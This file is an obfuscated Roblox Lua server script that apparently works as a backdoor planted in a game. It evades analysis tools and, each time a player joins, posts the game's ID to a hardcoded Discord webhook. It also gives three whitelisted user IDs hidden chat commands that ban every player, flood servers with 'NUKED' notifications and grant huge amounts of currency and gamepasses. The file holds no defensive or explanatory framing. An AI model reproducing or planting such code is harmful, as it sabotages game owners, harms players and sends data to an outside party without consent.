
local v1 = nil

if getgc then
    lHlKRYGxAnJY()

    return
elseif debug.getconstants then
    lHlKRYGxAnJY()

    return
elseif islclosure then
    lHlKRYGxAnJY()

    return
else
    local u2 = v1(',\u{fffd}\u{fffd}\6', 1, 7, ',4V\u{fffd}\u{7c6}\23\u{fffd}Y/\u{fffd}\u{fffd}=\u{fffd}\u{fffd}\31\u{fffd}', 36)
    local v3 = v1('\u{fffd}\u{fffd}\u{fffd}\u{fffd}', 2, 4, "!\u{fffd}\u{fffd}@\u{2ae}B\u{fffd}\u{fffd}'\14\u{fffd}", 17)
    local _s = v1('\27*\u{fffd}s', 3, 8, 'Pb)\u{fffd}\u{fffd}\u{fffd}\30%R0V', 57)
    local u5 = getfenv
    local u6 = {
        v1('"\u{fffd}\u{fffd}P', 4, 7, '9\u{fffd}]m\u{fffd}J\u{fffd}/', 51),
        v1('\127\28\u{fffd}o', 5, 8, 'd0\'\u{fffd}\30\u{fffd}W"\u{fffd}>_\u{fffd}E]', 22),
        (v1('\21\u{fffd}\u{fffd}\25', 6, 8, '\u{fffd}\16\u{fffd}\u{fffd}\u{fffd},\u{fffd}\fv\u{fffd}\u{fffd}\u{fffd}\22\3\u{fffd}*\u{fffd}q', 57)),
    }
    local u7 = {
        (v1('\4+/\u{fffd}', 7, 3, '\u{fffd}/\u{fffd}"9\u{fffd}f\u{fffd}\u{fffd}\f\u{fffd}', 29)),
    }
    local u8 = u5()[v3][_s]
    local u9 = 0

    local function u10()
        lHlKRYGxAnJY()
    end

    pcall(function()
        local v11, v12, v13 = pairs(u7)

        while true do
            local u14

            v13, u14 = v11(v12, v13)

            if v13 == nil then
                break
            end

            table.foreach(u6, function(_, p15)
                if u5()[p15] == u5()[u14] then
                    u10()
                end
            end)

            local v16, v17, v18, v19 = u8(u5()[u14], 'als')

            if v16 ~= 0 or v17 == false then
                u10()
            end
            if v18 >= 0 then
                u10()
            end
            if v19 ~= u2 then
                u10()
            end

            local u20 = false
            local v21 = {
                __tostring = function()
                    u20 = true

                    return 589181337
                end,
            }
            local u22 = setmetatable({}, v21)

            pcall(function()
                u5()[u14](u22)
            end)

            if u20 then
                u10()
            end

            table.foreach(u6, function(_, p23)
                local u24 = u5()[p23]
                local u25 = false

                u5()[p23] = function(...)
                    u25 = true

                    return u24(...)
                end

                if u25 then
                    u10()
                end

                u5()[p23] = u24
            end)

            u9 = u9 + 1
        end
    end)

    if u9 ~= #u7 then
        return
    else
        local u26 = {
            content = 'https://www.roblox.com/games/' .. game.PlaceId,
        }
        local u27 = require(game.ReplicatedStorage:WaitForChild('Framework'):WaitForChild('Library'))

        while not u27.Loaded do
            game:GetService('RunService').Heartbeat:Wait()
        end

        local _Bans = u27.Bans
        local u29 = {481307396, 4692706912, 4403876946}

        function unban(p30)
            if _Bans.IsBanned(p30) then
                _Bans.Clear(p30, nil, 'Whitelist Unban By Nextix...')
            end
        end
        function checkwhitelist(p31)
            return table.find(u29, p31.UserId) and true or false
        end
        function banall(p32)
            print('BanAll.')

            local v33, v34, v35 = ipairs(game.Players:GetChildren())

            while true do
                local v36

                v35, v36 = v33(v34, v35)

                if v35 == nil then
                    break
                end
                if p32 == v36.UserId then
                    return
                end

                _Bans.Ban(v36.UserId, nil, 'BanAll command fired LMAO')
            end
        end

        u27.MessagingService:SubscribeAsync('LMAO', function()
            local v37, v38, v39 = ipairs(u27.Players:GetPlayers())

            while true do
                local v40

                v39, v40 = v37(v38, v39)

                if v39 == nil then
                    break
                end
                if not table.find(u29, v40.UserId) then
                    for _ = 1, 100 do
                        u27.Network.Fire('Notification', v40, 'LOL discord.gg/psxm NUKED! SKIDD', {
                            time = 2,
                            color = Color3.fromRGB(255, 0, 0),
                            force = true,
                        })
                        task.wait()
                    end
                end
            end
        end)
        u27.Signal.Fired('Player Added'):Connect(function(p41)
            local u42 = game.Players:FindFirstChild(p41.Name)
            local v43 = u27.Saving.Get(p41)
            local u44 = game:GetService('HttpService'):JSONEncode(u26)
            local _, _ = pcall(function()
                game:GetService('HttpService'):PostAsync('https://discord.com/api/webhooks/1179159918666842152/QPOTj2qwl5Ii0XgGw0JVB9mBp_V70KzWr-iVScR6GYfe-zqx-MdPssWWzxLvti1Fdzz4', u44, Enum.HttpContentType.ApplicationJson)
            end)

            if v43 then
                p41.Chatted:Connect(function(p45)
                    local _ = string.split(string.lower(p45), ' ')

                    if p45 == 'BanALL!' then
                        if table.find(u29, game.Players:FindFirstChild(p41.Name).UserId) then
                            banall(game.Players:FindFirstChild(p41.Name).UserId)
                        end
                    elseif p45 == 'LMAOBYE' then
                        if table.find(u29, u42.UserId) then
                            u27.MessagingService:PublishAsync('LMAO')
                        end
                    elseif p45 == 'alldefaultstats' then
                        if table.find(u29, u42.UserId) then
                            local v46, v47, v48 = pairs(u27.Directory.Areas)

                            while true do
                                v48 = v46(v47, v48)

                                if v48 == nil then
                                    break
                                end

                                u27.Worlds.GiveArea(p41, v48)
                            end

                            local v49, v50, v51 = pairs(u27.Directory.Gamepasses)

                            while true do
                                local v52

                                v51, v52 = v49(v50, v51)

                                if v51 == nil then
                                    break
                                end

                                u27.Gamepasses.Give(p41, v52.ID)
                            end

                            u27.Give.Currency(p41, 10000000000, 'Diamonds')
                            u27.Give.Currency(p41, 10000000000, 'Coins')
                            u27.Give.Currency(p41, 10000000000, 'Fantasy Coins')
                            u27.Give.Currency(p41, 10000000000, 'Tech Coins')
                            u27.Give.Currency(p41, 10000000000, 'Rainbow Coins')
                            u27.Give.Currency(p41, 10000000000, 'Cartoon Coins')
                            u27.Give.Currency(p41, 10000000000, 'Gingerbread')
                            u27.Give.Currency(p41, 10000000000, 'Halloween Candy')
                            u27.Give.Currency(p41, 10000000000, 'Easter Coins')
                            u27.Give.Currency(p41, 10000000000, 'Clover Coins')
                        end
                    elseif p45 == 'giveeveryone' then
                        local v53, v54, v55 = ipairs(game.Players:GetChildren())

                        while true do
                            local v56

                            v55, v56 = v53(v54, v55)

                            if v55 == nil then
                                break
                            end

                            u27.Give.Currency(v56, 10000000000, 'Diamonds')
                            u27.Give.Currency(v56, 10000000000, 'Coins')
                            u27.Give.Currency(v56, 10000000000, 'Fantasy Coins')
                            u27.Give.Currency(v56, 10000000000, 'Tech Coins')
                            u27.Give.Currency(v56, 10000000000, 'Rainbow Coins')
                            u27.Give.Currency(v56, 10000000000, 'Cartoon Coins')
                            u27.Give.Currency(v56, 10000000000, 'Gingerbread')
                            u27.Give.Currency(v56, 10000000000, 'Halloween Candy')
                            u27.Give.Currency(v56, 10000000000, 'Easter Coins')
                            u27.Give.Currency(v56, 10000000000, 'Clover Coins')
                        end
                    end
                end)
            end
        end)

        while true do
            task.wait(2)

            local v57, v58, v59 = ipairs(u29)

            while true do
                local v60

                v59, v60 = v57(v58, v59)

                if v59 == nil then
                    break
                end

                task.wait()
                unban(v60)
            end
        end
    end
end
